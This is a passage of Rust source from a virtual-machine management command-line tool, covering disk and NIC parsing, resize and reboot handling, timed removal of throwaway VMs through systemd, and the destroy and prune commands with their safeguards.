        out.push(delonix_vm::DeviceChange::AddDisk(parse_disk_add(d)?));
    }
    for n in nic_add {
        out.push(delonix_vm::DeviceChange::AddNic(parse_nic_add(n)?));
    }
    Ok(out)
}

fn device_change_label(c: &delonix_vm::DeviceChange, live: bool) -> String {
    use delonix_vm::DeviceChange as D;
    match (c, live) {
        (D::AddDisk(d), true) => super::po::tf("disk {disk} attached", &[("disk", &d.source)]),
        (D::AddDisk(d), false) => super::po::tf(
            "disk {disk} recorded for the next boot",
            &[("disk", &d.source)],
        ),
        (D::AddNic(n), true) => super::po::tf(
            "NIC on {source} attached",
            &[("source", n.source.as_deref().unwrap_or(n.kind.as_str()))],
        ),
        (D::AddNic(n), false) => super::po::tf(
            "NIC on {source} recorded for the next boot",
            &[("source", n.source.as_deref().unwrap_or(n.kind.as_str()))],
        ),
        (D::RemoveDisk(k), true) => super::po::tf("disk {disk} removed", &[("disk", k)]),
        (D::RemoveDisk(k), false) => {
            super::po::tf("disk {disk} removed from the next boot", &[("disk", k)])
        }
        (D::RemoveNic(m), true) => super::po::tf("NIC {mac} removed", &[("mac", m)]),
        (D::RemoveNic(m), false) => {
            super::po::tf("NIC {mac} removed from the next boot", &[("mac", m)])
        }
    }
}

/// `<path>[,bus=…][,format=…][,ro]`. The path is made absolute: the record
/// outlives the directory the command ran in. Pure but for that.
fn parse_disk_add(spec: &str) -> Result<delonix_vm::ExtraDisk> {
    let mut parts = spec.split(',');
    let path = parts.next().unwrap_or("").trim();
    if path.is_empty() {
        return Err(Error::Invalid(super::po::tf(
            "--disk-add '{value}': expected `<path>[,bus=virtio|sata|scsi|ide][,format=qcow2|raw][,ro]`",
            &[("value", spec)],
        )));
    }
    let source = std::path::absolute(path)
        .map(|p| p.to_string_lossy().into_owned())
        .unwrap_or_else(|_| path.to_string());
    let mut d = delonix_vm::ExtraDisk {
        source,
        ..Default::default()
    };
    for p in parts {
        match p.trim().split_once('=') {
            // `ide` was missing here while the manifest documented it and both
            // providers take it: the two entry points to one field disagreed.
            Some(("bus", v)) if EXTRA_DISK_BUSES.contains(&v) => d.bus = v.into(),
            Some(("format", v)) if matches!(v, "qcow2" | "raw") => d.format = v.into(),
            None if p.trim() == "ro" => d.read_only = true,
            _ => {
                return Err(Error::Invalid(super::po::tf(
                    "--disk-add '{value}': '{part}' is not one of bus=virtio|sata|scsi|ide, \
                     format=qcow2|raw, ro",
                    &[("value", spec), ("part", p.trim())],
                )))
            }
        }
    }
    Ok(d)
}

/// `network:<name>`, `bridge:<name>` or `user`, then `[,model=…][,mac=…]`. Pure.
fn parse_nic_add(spec: &str) -> Result<delonix_vm::ExtraNic> {
    let bad = || {
        Error::Invalid(super::po::tf(
            "--nic-add '{value}': expected `network:<name>`, `bridge:<name>` or `user`, then \
             `[,model=…][,mac=…]`",
            &[("value", spec)],
        ))
    };
    let mut parts = spec.split(',');
    let head = parts.next().unwrap_or("").trim();
    let mut n = delonix_vm::ExtraNic::default();
    match head.split_once(':') {
        Some((kind @ ("network" | "bridge"), src)) if !src.trim().is_empty() => {
            n.kind = kind.into();
            n.source = Some(src.trim().into());
        }
        None if head == "user" => n.kind = "user".into(),
        _ => return Err(bad()),
    }
    for p in parts {
        match p.trim().split_once('=') {
            Some(("model", v)) if !v.is_empty() => n.model = v.into(),
            Some(("mac", v)) if v.split(':').count() == 6 => n.mac = Some(v.into()),
            _ => return Err(bad()),
        }
    }
    Ok(n)
}

/// `vm resize`'s flags as the engine's request. Pure.
fn resize_request_from_flags(
    vcpus: Option<u32>,
    memory: Option<String>,
    disk_size_gib: Option<u32>,
    vcpus_max: Option<u32>,
    memory_max: Option<&str>,
    no_hotplug: bool,
) -> Result<delonix_vm::ResizeRequest> {
    let memory_max_mib = match memory_max {
        Some(s) => Some(delonix_vm::parse_mem_mib(s).ok_or_else(|| {
            Error::Invalid(super::po::tf(
                "--memory-max: '{value}' is not a size this engine understands (e.g. \
                 2G, 1024M, 2Gi)",
                &[("value", s)],
            ))
        })?),
        None => None,
    };
    Ok(delonix_vm::ResizeRequest {
        vcpus,
        memory,
        disk_size_gib,
        vcpus_max: if no_hotplug {
            Some(None)
        } else {
            vcpus_max.map(Some)
        },
        memory_max_mib: if no_hotplug {
            Some(None)
        } else {
            memory_max_mib.map(Some)
        },
    })
}

/// What is wrong with a VM document's shape, as the manifest declares it —
/// for `stack validate` and the apply gate. The boot size an image would
/// supply is not known here (that needs the image store), so an undeclared
/// one reads as the engine's own fallback (1 vCPU, 1G); [`desired`] checks
/// again with the resolved values. `None` when nothing is wrong, or when the
/// spec does not parse (that is reported elsewhere).
pub(crate) fn shape_problem(doc: &ManifestDoc) -> Option<String> {
    let spec: VmSpec = vm_spec_of(doc).ok()?;
    manifest_ceilings(
        &doc.metadata.name,
        spec.vcpus.unwrap_or(1),
        spec.memory.as_deref().unwrap_or("1G"),
        spec.vcpus_max,
        spec.memory_max.as_deref(),
    )
    .err()
    .map(|e| match e {
        Error::Invalid(m) => m,
        other => other.to_string(),
    })
}

/// The cold reshape a reboot-class diff asks for, as the engine takes it.
/// `None` when no diff touches the shape (a CH `network` change only needs
/// the stop: the next start rebuilds the NIC from the manifest). Pure.
pub(crate) fn resize_request_of(
    diffs: &[super::reconcile::FieldDiff],
) -> Result<Option<delonix_vm::ResizeRequest>> {
    let mut req = delonix_vm::ResizeRequest::default();
    let mut any = false;
    for d in diffs.iter().filter(|d| d.reboot) {
        let to = d.to.as_deref();
        match d.field.as_str() {
            "vcpus" => {
                if let Some(v) = to {
                    req.vcpus =
                        Some(v.trim().parse().map_err(|_| {
                            Error::Invalid(format!("vm: vcpus '{v}' is not a number"))
                        })?);
                    any = true;
                }
            }
            "memory" => {
                if let Some(v) = to {
                    req.memory = Some(v.to_string());
                    any = true;
                }
            }
            "vcpusMax" => {
                req.vcpus_max = Some(match to {
                    Some(v) => Some(v.trim().parse().map_err(|_| {
                        Error::Invalid(format!("vm: vcpusMax '{v}' is not a number"))
                    })?),
                    None => None,
                });
                any = true;
            }
            "memoryMax" => {
                req.memory_max_mib = Some(match to {
                    Some(v) => Some(delonix_vm::parse_mem_mib(v).ok_or_else(|| {
                        Error::Invalid(format!("vm: memoryMax '{v}' is not a size"))
                    })?),
                    None => None,
                });
                any = true;
            }
            _ => {}
        }
    }
    Ok(any.then_some(req))
}

/// Applies a VM's reboot-class changes (ADR-0012), before the creation layer
/// starts it again: stops it if `running`, writes the new shape where the next
/// boot reads it ([`delonix_vm::resize_shape`] — the record, and a remote
/// node's own config), and leaves the start to the VM layer, the one path that
/// starts every VM. The overlay disk is never touched.
pub(crate) fn converge_across_reboot(
    name: &str,
    diffs: &[super::reconcile::FieldDiff],
    running: bool,
) -> Result<()> {
    let base = state_root();
    converge_across_reboot_with(
        name,
        diffs,
        running,
        &RebootSteps {
            check: &|n, r| delonix_vm::check_resize_shape(&base, n, r).map_err(Error::from),
            stop: &|n| delonix_vm::stop(&base, n).map_err(Error::from),
            reshape: &|n, r| {
                delonix_vm::resize_shape(&base, n, r)
                    .map(|_| ())
                    .map_err(Error::from)
            },
            start: &|n| delonix_vm::start(&base, n).map(|_| ()).map_err(Error::from),
        },
    )
}

/// The four engine calls a reboot makes, injected so the ORDER is testable
/// without a VM: the check comes before the stop, always.
struct RebootSteps<'a> {
    check: &'a dyn Fn(&str, &delonix_vm::ResizeRequest) -> Result<()>,
    stop: &'a dyn Fn(&str) -> Result<()>,
    reshape: &'a dyn Fn(&str, &delonix_vm::ResizeRequest) -> Result<()>,
    start: &'a dyn Fn(&str) -> Result<()>,
}

fn converge_across_reboot_with(
    name: &str,
    diffs: &[super::reconcile::FieldDiff],
    running: bool,
    steps: &RebootSteps<'_>,
) -> Result<()> {
    let fields: Vec<&str> = diffs
        .iter()
        .filter(|d| d.reboot)
        .map(|d| d.field.as_str())
        .collect();
    let req = resize_request_of(diffs)?;
    // Every rule the reshape applies, BEFORE the stop: a shape it would
    // refuse must never cost the downtime.
    if let Some(req) = &req {
        (steps.check)(name, req)?;
    }
    if running {
        println!(
            "{}",
            super::po::tf(
                "vm/{name}: stopping to apply {fields} (the disk is kept)",
                &[("name", name), ("fields", &fields.join(", "))],
            )
        );
        (steps.stop)(name)?;
    }
    let Some(req) = req else {
        return Ok(());
    };
    match (steps.reshape)(name, &req) {
        Ok(()) => Ok(()),
        Err(e) if running => Err(restart_after_failed_reshape(name, e, steps.start)),
        Err(e) => Err(e),
    }
}

/// A reshape that failed AFTER the stop: the VM is started again on the shape
/// it had, and that is said; if the start fails too, it is said loudly that
/// the VM was left STOPPED and how to bring it back. The reshape's own error
/// is returned unchanged, so its class (and exit code) survives.
fn restart_after_failed_reshape(
    name: &str,
    err: Error,
    start: &dyn Fn(&str) -> Result<()>,
) -> Error {
    match start(name) {
        Ok(()) => output::warn(&super::po::tf(
            "vm/{name}: the new shape was refused after the stop — nothing was changed, and \
             the VM was started again on its previous shape",
            &[("name", name)],
        )),
        Err(again) => output::warn(&super::po::tf(
            "vm/{name}: the new shape was refused after the stop, and the VM could not be \
             started again ({again}): it is STOPPED — bring it back with `delonix vm start {name}`",
            &[("name", name), ("again", &again.to_string())],
        )),
    }
    err
}

/// `vm prune` — the VM half of the reclaim family, with the one semantic
/// difference that matters.
///
/// `container prune` removes every stopped container without asking twice,
/// because a stopped container is a corpse. This does not, because a stopped VM
/// is a machine at rest: on the host this was written against, all seventeen
/// VMs were stopped, and the Docker semantics would have deleted the lab.
///
/// So the default sweeps leftovers only, and the preview names them before the
/// prompt. `--stopped` opts into the destructive half, and gets its own line in
/// the warning rather than being folded into the same sentence.
/// Annotation that marks a throwaway VM; its value is the grace period in
/// seconds between the stop and the destroy (`0` = immediately).
const EPHEMERAL_ANNOTATION: &str = "delonix.io/ephemeral-rm-after";

/// `30s`, `10m`, `2h`, `1d` — or a bare number of seconds. `None` for anything
/// else, and for zero (a zero grace is spelled `--rm`).
fn parse_grace(spec: &str) -> Option<u64> {
    let s = spec.trim();
    let (num, mult) = match s.chars().last()? {
        's' => (&s[..s.len() - 1], 1),
        'm' => (&s[..s.len() - 1], 60),
        'h' => (&s[..s.len() - 1], 3600),
        'd' => (&s[..s.len() - 1], 86400),
        c if c.is_ascii_digit() => (s, 1),
        _ => return None,
    };
    let n: u64 = num.parse().ok()?;
    n.checked_mul(mult).filter(|v| *v > 0)
}

fn fmt_grace(secs: u64) -> String {
    match secs {
        s if s % 86400 == 0 => format!("{}d", s / 86400),
        s if s % 3600 == 0 => format!("{}h", s / 3600),
        s if s % 60 == 0 => format!("{}m", s / 60),
        s => format!("{s}s"),
    }
}

/// `--rm` / `--rm-after` -> the grace in seconds, or `None` for a normal VM.
fn ephemeral_policy(rm: bool, rm_after: Option<&str>) -> Result<Option<u64>> {
    match rm_after {
        Some(spec) => parse_grace(spec).map(Some).ok_or_else(|| {
            Error::Invalid(super::po::tf(
                "invalid --rm-after '{spec}' — use a positive duration such as 30s, 10m, 2h or 1d",
                &[("spec", spec)],
            ))
        }),
        None => Ok(rm.then_some(0)),
    }
}

fn mark_ephemeral(name: &str, grace: u64) -> Result<()> {
    annotate(name, |a| {
        a.insert(EPHEMERAL_ANNOTATION.into(), grace.to_string());
    })
}

/// The throwaway grace of a VM, if it is one.
fn ephemeral_grace(vm: &delonix_compute::Vm) -> Option<u64> {
    vm.annotations.get(EPHEMERAL_ANNOTATION)?.parse().ok()
}

/// The transient unit that removes a throwaway VM later. A unit name takes no
/// `/`, and a VM name takes no `:`, so `prod/web` and `prod-web` stay two units.
fn removal_unit(name: &str) -> String {
    format!("delonix-vm-rm-{}", name.replace('/', ":"))
}

/// What happens to a throwaway VM once it is stopped: destroyed right away, or
/// — with a grace period — handed to a systemd transient timer that destroys it
/// later. No daemon of ours: systemd owns the wait, and the destroy it runs is
/// guarded by `--if-stopped`, so a VM restarted meanwhile is left alone.
/// Best effort — a stopped VM must never turn `vm stop` into an error.
fn after_stopped(base: &std::path::Path, name: &str) {
    let Ok(vm) = delonix_vm::status(base, name) else {
        return;
    };
    // Stopped, and not finished: a throwaway VM goes when its guest does.
    if vm.is_suspended() {
        return;
    }
    let Some(grace) = ephemeral_grace(&vm) else {
        return;
    };
    if grace == 0 {
        let _ = cmd_destroy(base, &[name.to_string()], true, false);
        return;
    }
    let unit = removal_unit(name);
    // Already armed: leave it alone. Scheduling again (every `vm ls` reaps)
    // failed with «unit already loaded» and, once the unit had failed, re-armed
    // the deadline so the destroy never arrived.
    let armed = Command::new("systemctl")
        .args(["--user", "--quiet", "is-active", &format!("{unit}.timer")])
        .status()
        .map(|s| s.success())
        .unwrap_or(false);
    if armed {
        return;
    }
    // The transient unit starts with a CLEAN environment, so the state root
    // this VM lives in has to be handed over explicitly — otherwise the timer
    // fires against the default root and answers «no such VM».
    let mut sched = Command::new("systemd-run");
    sched.args([
        "--user",
        "--collect",
        "--quiet",
        &format!("--unit={unit}"),
        &format!("--on-active={grace}s"),
        // The transient timer inherits systemd's 1 min AccuracySec, which made
        // `--rm-after 1m` fire anywhere between 1 and 2 minutes.
        "--timer-property=AccuracySec=1s",
        &format!("--setenv=DELONIX_ROOT={}", base.display()),
    ]);
    if let Some(dir) = std::env::var_os("DELONIX_NET_RUNTIME_DIR") {
        sched.arg(format!(
            "--setenv=DELONIX_NET_RUNTIME_DIR={}",
            dir.to_string_lossy()
        ));
    }
    let ok = sched
        .arg("--")
        .arg(delonix_host::dispatch::cli_bin())
        .args(["vm", "destroy", "--force", "--if-stopped", "--", name])
        .status()
        .map(|s| s.success())
        .unwrap_or(false);
    if ok {
        eprintln!(
            "{}",
            super::po::tf(
                "throwaway VM '{name}' will be destroyed in {after}",
                &[("name", name), ("after", &fmt_grace(grace))],
            )
        );
    } else {
        // Already scheduled by an earlier stop is the usual reason; a missing
        // systemd is the other. Say so instead of promising a cleanup.
        eprintln!(
            "{}",
            super::po::tf(
                "could not schedule the removal of '{name}' (already scheduled, or no user systemd) — `delonix vm destroy {name}` removes it now",
                &[("name", name)],
            )
        );
    }
}

/// Disarms the `--rm-after` timer of a VM that is being destroyed by other
/// means (`vm destroy`, or the timer itself). Left armed it fires later,
/// answers «no such VM» and leaves a failed unit behind — and would hit a NEW
/// VM re-created under the same name. Best effort: no user systemd, or no
/// timer, is the ordinary case and not worth a message.
fn cancel_scheduled_removal(name: &str) {
    let unit = removal_unit(name);
    for verb in [
        ["stop", &format!("{unit}.timer")],
        ["reset-failed", &format!("{unit}.service")],
    ] {
        let _ = Command::new("systemctl")
            .args(["--user", "--quiet"])
            .args(verb)
            .stderr(std::process::Stdio::null())
            .status();
    }
}

/// Destroys/schedules throwaway VMs found stopped — the guest-poweroff case,
/// which never passed through `vm stop`.
fn reap_ephemeral(base: &std::path::Path) {
    let Ok(vms) = delonix_vm::list(base) else {
        return;
    };
    for vm in vms {
        if ephemeral_grace(&vm).is_some()
            && !matches!(vm.status, delonix_model::records::Status::Running)
        {
            after_stopped(base, &vm_ref(&vm));
        }
    }
}

fn cmd_destroy(
    base: &std::path::Path,
    names: &[String],
    force: bool,
    purge_disks: bool,
) -> Result<()> {
    // Exits here with the exit-code CLASS of the failures (4 = no such VM,
    // 5 = conflict, …), the same as `for_each_id` does for containers: a
    // generic 1 would make «it does not exist» indistinguishable from
    // «the provider refused», which is the distinction a script needs.
    let mut codes: Vec<i32> = Vec::new();
    for name in names {
        // Same live display as `vm create`: a spinner per stage, a tick and
        // the time it took when it ends. STDERR is human; STDOUT keeps the
        // summary line. Without a TTY it degrades to one line per stage.
        eprintln!(
            "{}",
            super::po::tf("Destroying VM '{name}'…", &[("name", name)])
        );
        let prog = std::cell::RefCell::new(super::output::Progress::new());
        let render = |s: delonix_vm::DestroyStage| {
            use delonix_vm::DestroyStage::*;
            let (step, icon) = match s {
                Provider(b) => (
                    super::po::tf(
                        "powering off and removing from {backend}",
                        &[("backend", b)],
                    ),
                    "🛑",
                ),
                Overlay => (super::po::t("deleting the overlay disk").to_string(), "💽"),
                ExtraDisks(n) => (
                    super::po::tf("deleting {n} extra disk(s)", &[("n", &n.to_string())]),
                    "🗄",
                ),
                SeedAndSnapshots => (
                    super::po::t("deleting the cloud-init seed and snapshots").to_string(),
                    "📸",
                ),
                RuntimeState => (
                    super::po::t("deleting sockets, logs and domain XML").to_string(),
                    "🧹",
                ),
                Record => (super::po::t("removing the VM record").to_string(), "🗑"),
            };
            let mut p = prog.borrow_mut();
            p.ok();
            p.step(&step, icon);
        };
        let res = delonix_vm::destroy_with(base, name, force, purge_disks, &render);
        if res.is_ok() {
            prog.borrow_mut().ok();
        }
        drop(prog);
        match res {
            Ok(d) => {
                cancel_scheduled_removal(name);
                let n = d.removed.len().to_string();
                let size = super::output::fmt_size(d.freed_bytes);
                println!(
                    "{}",
                    match &d.provider_released {
                        // Remote storage: what the node released is not in the
                        // local numbers, and «0 B freed» would read as «nothing».
                        Some(b) => super::po::tf(
                            "destroyed {name} — {n} local artifact(s), {size} freed here; disks and snapshots released on {backend}",
                            &[("name", name), ("n", &n), ("size", &size), ("backend", b)],
                        ),
                        None => super::po::tf(
                            "destroyed {name} — {n} artifact(s), {size} freed",
                            &[("name", name), ("n", &n), ("size", &size)],
                        ),
                    }
                );
                for r in &d.removed {
                    println!("  - {r}");
                }
                for k in &d.kept {
                    eprintln!("  {} {k}", super::po::t("kept:"));
                }
            }
            Err(e) => {
                let e: delonix_model::Error = e.into();
                eprintln!(
                    "{name}: [{}] {}",
                    delonix_model::codes::label(e.number()),
                    super::po::t_dyn(&e.to_string())
                );
                if !force && e.number() != 4501 {
                    eprintln!(
                        "{}",
                        super::po::t(
                            "  the record was kept intact; retry with --force to drop the local state"
                        )
                    );
                }
                codes.push(super::exitcode::for_error(&e));
            }
        }
    }
    if !codes.is_empty() {
        std::process::exit(super::exitcode::merge(&codes));
    }
    Ok(())
}

fn cmd_prune(base: &std::path::Path, stopped: bool, force: bool) -> Result<()> {
    let mut lines = Vec::new();
    // ONE scan answers both questions about `vms/`: what a prune would take,
    // and what nothing accounts for but prune deliberately leaves alone.
    let scan = super::prune::scan_vm_state(base)?;
    let entries = scan.doomed();
    // Reporting only, and printed BEFORE the confirmation so it shows even when
    // there is nothing to prune: on the host this was written against, 53 GiB
    // in `vms/hadata` and `vms/pbs` had no name anywhere. The rule that keeps
    // them out of the sweep is right (a bare directory is somebody's data);
    // what was missing was somebody saying they exist.
    let unreferenced = scan.unreferenced();
    if !unreferenced.is_empty() {
        let vms_dir = base.join("vms");
        let bytes: u64 = unreferenced
            .iter()
            .map(|e| delonix_volume::measure(&vms_dir.join(e)).bytes)
            .sum();
        let size = super::output::fmt_size(bytes);
        let heading = super::prune::by_count(
            unreferenced.len(),
            &super::po::tf(
                "1 directory under `vms/` ({size}) has no VM record pointing into it:",
                &[("size", &size)],
            ),
            super::po::tf(
                "{n} directories under `vms/` ({size}) have no VM record pointing into them:",
                &[("n", &unreferenced.len().to_string()), ("size", &size)],
            ),
        );
        println!(
            "{}\n{}\n",
            super::prune::listed(&heading, &unreferenced),
            super::output::dim(super::po::t(
                "`vm prune` will NOT take these — a bare directory is somebody's data, and that rule once stopped a sweep from destroying 53 GiB of live disks. They are named here because until now nothing named them at all; removing them is your call."
            ))
        );
    }
    if !entries.is_empty() {
        lines.push(super::prune::listed(
            &super::prune::by_count(
                entries.len(),
                super::po::t("1 orphan entry will be removed from the VM state directory:"),
                super::po::tf(
                    "{n} orphan entries will be removed from the VM state directory:",
                    &[("n", &entries.len().to_string())],
                ),
            ),
            &entries,
        ));
    }
    if stopped {
        let doomed = super::prune::stopped_vms(&delonix_vm::list(base)?);
        if !doomed.is_empty() {
            lines.push(super::prune::listed(
                &super::prune::by_count(
                    doomed.len(),
                    super::po::t("1 VM will be DESTROYED, disks included:"),
                    super::po::tf(
                        "{n} VMs will be DESTROYED, disks included:",
                        &[("n", &doomed.len().to_string())],
                    ),
                ),
                &doomed,
            ));
        }
    }
    let preview = (!lines.is_empty()).then(|| lines.join("\n"));

    if !super::prune::confirm(
        force,
        super::po::t(
            "`vm prune` removes the VM state nothing references — pass --force to confirm when \
             not on a terminal",
        ),
        preview,
        super::po::t(if stopped {
            "--stopped was given: every VM that is not running will be removed, disks included. \
             Continue? [y/N]"
        } else {
            "Declared VMs and the disks their records point to are left alone. Continue? [y/N]"
        }),
    )? {
        return Ok(());
    }

    let v = super::prune::sweep_vms(base, stopped)?;
    let mut tally = super::output::Tally::done();
    tally
        .add(super::po::t("orphan entries"), v.entries as u64)
        .add(super::po::t("VMs"), v.vms as u64);
    super::prune::print_freed(&tally, Some(v.freed));
    if !v.failed.is_empty() {
        return Err(delonix_vm::Error::Command {
            context: "vm prune",
            message: format!(
                "{} VM(s) could not be destroyed: {} — see the errors above, or use `vm destroy --force`",
                v.failed.len(),
                v.failed.join(", ")
            ),
        }
        .into());
    }
    Ok(())
}

/// Records that this stack owns the VM, and what it last applied — and, when
/// this apply CREATED it, what it was created with (`created`).
pub(crate) fn stamp(
    name: &str,
    stack: &str,
    fields: &std::collections::BTreeMap<String, String>,
    created: Option<&std::collections::BTreeMap<String, String>>,
    protected: bool,
) -> Result<()> {
    stamp_in(&state_root(), name, stack, fields, created, protected)
}

fn stamp_in(
    base: &std::path::Path,
    name: &str,
    stack: &str,
    fields: &std::collections::BTreeMap<String, String>,
    created: Option<&std::collections::BTreeMap<String, String>>,
    protected: bool,
) -> Result<()> {
    let (st, record) = record_store(base, name)?;
    let created = created.map(super::reconcile::encode_last_applied);
    // The document's own labels go on with the stamp: the one step every
    // applied VM passes through, created or adopted.
    let own = super::reconcile::labels_delta(
        None,
        fields
            .get(super::reconcile::LABELS_FIELD)
            .map(String::as_str),
    );
    st.update(record, |vm| {
        set_labels(&mut vm.labels, &own);
        vm.labels
            .insert(super::reconcile::STACK_LABEL.into(), stack.to_string());
        if protected {
            vm.labels
                .insert(super::reconcile::PROTECT.into(), "true".into());
        }
        vm.labels
            .insert(super::reconcile::MANAGED_BY.into(), "delonix".into());
        super::reconcile::stamp_annotations(&mut vm.annotations, fields, k::VM);
        if let Some(created) = &created {
            vm.annotations
                .insert(super::conditions::CREATED_SPEC.into(), created.clone());
        }
        super::credentials::record(&mut vm.annotations, fields);
        true
    })?;
    Ok(())
}

/// Sets and removes labels on a VM record — the shape `labels_delta` gives.
fn set_labels(
    labels: &mut std::collections::BTreeMap<String, String>,
    delta: &[(String, Option<String>)],
) {
    for (key, value) in delta {
        match value {
            Some(v) => {
                labels.insert(key.clone(), v.clone());
            }
            None => {
                labels.remove(key);
            }
        }
    }
}

/// Applies the hot part of a plan: labels and credentials (bookkeeping on the
/// record), and a vCPU/memory growth inside the hotplug ceiling, added live
/// (ADR-0068). Reboot-class diffs were applied before the creation layer
/// ([`converge_across_reboot`]) and are skipped here. Anything else reaching
/// here is a bug in the plan's classification, and is refused instead of
/// half-applied.
pub(crate) fn converge(name: &str, diffs: &[super::reconcile::FieldDiff]) -> Result<()> {
    let (st, record) = record_store(&state_root(), name)?;
    let mut grow_vcpus: Option<u32> = None;
    let mut grow_memory: Option<String> = None;
    for d in diffs {
        if d.reboot {
            continue;
        }
        match d.field.as_str() {
            "vcpus" if d.hot => {
                grow_vcpus = d.to.as_deref().and_then(|v| v.trim().parse().ok());
            }
            "memory" if d.hot => grow_memory = d.to.clone(),
            "labels" => {
                let delta = super::reconcile::labels_delta(d.from.as_deref(), d.to.as_deref());
                st.update(record, |vm| {
                    set_labels(&mut vm.labels, &delta);
                    true
                })?;
            }
            // Written by `stamp` with the rest of what this apply declared.
            "credentials" => {}
            // ADR-0130 D1: recorded at once, published from the next boot
            // (the same path as `vm update --publish-add/--publish-rm`).
            "ports" => {
                let (add, rm) = ports_delta(d.from.as_deref(), d.to.as_deref());
                let (vm, pending) = super::vm_publish::update(&state_root(), name, &add, &rm)?;
                print_published_ports(name, &vm, pending);
            }
            other => {
                return Err(Error::Invalid(format!(
                    "vm/{name}: '{other}' does not converge hot — bug in \
                     `reconcile::hot_fields`"
                )))
            }
        }
    }
    if grow_vcpus.is_some() || grow_memory.is_some() {
        grow_live(name, grow_vcpus, grow_memory.as_deref())?;
    }
    Ok(())
}

/// A live growth the plan classified hot. A `partial` outcome (the guest has
/// not onlined it yet, ADR-0068 D4) is reported and does NOT fail the apply:
/// the record already holds the new size, so a restart keeps it, and the next
/// plan is clean.
fn grow_live(name: &str, vcpus: Option<u32>, memory: Option<&str>) -> Result<()> {
    let (vm, outcomes) = delonix_vm::update(
        &state_root(),
        name,
        vcpus,
        memory,
        std::time::Duration::from_secs(60),
    )?;
    for (field, outcome) in outcomes {
        let value = match field {
            "vcpus" => vm.vcpus.to_string(),
            _ => vm.memory.clone(),
        };
        match outcome {
            delonix_vm::HotplugOutcome::Complete => println!(
                "{}",
                super::po::tf(
                    "vm/{name}: {field} -> {value} live (complete)",
                    &[("name", name), ("field", field), ("value", &value)],
                )
            ),
            delonix_vm::HotplugOutcome::Partial { reason } => output::warn(&super::po::tf(
                "vm/{name}: {field} -> {value} live, but the guest has not taken it yet \
                 (partial): {reason}",
                &[
                    ("name", name),
                    ("field", field),
                    ("value", &value),
                    ("reason", &reason),
                ],
            )),
        }
    }
    Ok(())
}

/// Destroys a VM so the normal creation path can rebuild it. **The overlay disk
/// goes with it** — everything the guest wrote. That is the whole reason a VM
/// change is refused without `--replace`.
pub(crate) fn remove_for_replace(name: &str) -> Result<()> {
    Ok(delonix_vm::remove_force(&state_root(), name)?)
}

/// Looks a disk REFERENCE up in the VM image store: a name this engine knows
/// becomes the qcow2 path the engine boots, and brings the image's metadata
/// with it; anything else (a path, a file downloaded from a URL) passes through
/// untouched.
///
/// **One function because the two callers diverged.** `vm create` has always
/// done this and the manifest never did, so the very same string worked as
/// `--disk` and answered `image not found` as `spec.disk` — and, worse, the
/// metadata it never fetched is what tells an appliance apart from a cloud
/// image, so the declarative path generated a cloud-init seed for a guest that
/// reads none while the CLI refused the same request.
///
/// **A PATH into the store is the same image as its name, and has to answer the
/// same.** Naming `opnsense:26.1` refused `hostname`/`sshKeys` on an appliance
/// while spelling out `…/vm-images/opnsense_26.1.qcow2` accepted them and
/// attached a seed the guest never reads — and the absolute path is precisely
/// the workaround someone reaches for when a name is not accepted, so the check
/// was contournable by the very move the earlier bug taught. Same for the
/// image's `VCPUS`/`MEMORY`/`HYPERVISOR`: they applied under one spelling and
/// not the other. So the lookup falls back to [`image_at_path`].
///
/// A qcow2 that is NOT in the store still resolves to itself with no metadata,
/// and that is honest rather than a gap: nothing on this machine records what
/// an arbitrary disk is, so there is no appliance flag to read and no defaults
/// to apply. What is fixed is a store image referred to by its own path.
///
/// Never builds anything: `desired` (a plan) calls this too, and computing a
/// plan cannot create.
///
/// Takes the store instead of opening one so the lookup itself is testable
/// against a store made in a temp directory, without a real image on the host.
pub(crate) fn resolve_image_ref(
    store: &super::vmimage::VmImageStore,
    reference: &str,
) -> (String, Option<super::vmimage::VmImage>) {
    if let Ok(meta) = store.get(reference) {
        return (
            store.qcow2_path(reference).to_string_lossy().into_owned(),
            Some(meta),
        );
    }
    if let Some((path, meta)) = image_at_path(store, reference) {
        return (path, Some(meta));
    }
    (reference.to_string(), None)
}

/// The store entry whose qcow2 IS this path, or `None`.
///
/// Compares CANONICALIZED paths and not strings — the same reason
/// `vms_backed_by` does it a file away: `./x.qcow2`, `~/…/x.qcow2` and a path
/// through a symlinked home are one file, and a string compare would call them
/// three. A reference that cannot be canonicalized (a name, a disk that means
/// something on a remote node, a tag not built yet) simply is not a local path
/// and falls through — which is why this can run on every reference without
/// deciding anything about the ones it does not recognise.
///
/// Returns `qcow2_path(name)` and NOT the canonical path, so that naming an
/// image and pointing at it produce the very same string. Two spellings that
/// resolved to two strings would read as drift to the reconciler, and a `Vm`
/// drift is a `Replace` — which throws the overlay disk away.
/// A VM's login (ADR-0048 D4): its declared block, else the catalogue entry of
/// the image its base disk is. A disk that is not an image of the store (a path,
/// a downloaded file) has no catalogue entry, and no store means no lookup.
pub(crate) fn credentials_of(
    vm: &delonix_compute::Vm,
    images: Option<&super::vmimage::VmImageStore>,
    reveal: bool,
) -> super::credentials::View {
    use delonix_compute::credentials as cr;
    let declared = super::credentials::declared_on(&vm.annotations);
    let entry = if declared.is_some() {
        None
    } else {
        images
            .and_then(|s| image_at_path(s, &vm.disk))
            .and_then(|(_, img)| cr::vm_default(&img.name))
    };
    super::credentials::view(
        cr::resolve(declared.as_ref(), entry, &[]),
        reveal,
        &super::credentials::read_secret,
    )
}

fn image_at_path(
    store: &super::vmimage::VmImageStore,
    reference: &str,
) -> Option<(String, super::vmimage::VmImage)> {
    let want = std::fs::canonicalize(reference).ok()?;
    for img in store.list().ok()? {
        let p = store.qcow2_path(&img.name);
        if std::fs::canonicalize(&p).is_ok_and(|c| c == want) {
            return Some((p.to_string_lossy().into_owned(), img));
        }
    }
    None
}

/// The cloud-init fields a manifest/CLI asked for, when the image runs no
/// cloud-init at all (an appliance: OPNsense, Proxmox, TrueNAS). Each pair is
/// `(was it given, what the caller wrote)` — the CLI names flags, the manifest
/// names spec fields, and the error quotes back whichever the caller actually
/// typed.
///
/// Refuse rather than drop: silently ignoring an option the caller passed is
/// the failure this repo names as its worst.
fn refuse_cloud_init_on_appliance(asked: &[(bool, &str)]) -> Result<()> {
    let given: Vec<&str> = asked
        .iter()
        .filter(|(g, _)| *g)
        .map(|(_, label)| *label)
        .collect();
    if given.is_empty() {
        return Ok(());
    }
    Err(Error::Invalid(super::po::tf(
        "{flags}: this image is an appliance and does not run cloud-init, so these would be \
         silently ignored — configure it on first boot (console or web UI), or pass your own \
         `--seed` if you know the guest reads one",
        &[("flags", &given.join(", "))],
    )))
}

/// Where a `kind: VirtualMachine` gets its base disk. Three answers since
/// ADR-0144 A4, and exactly one per document.
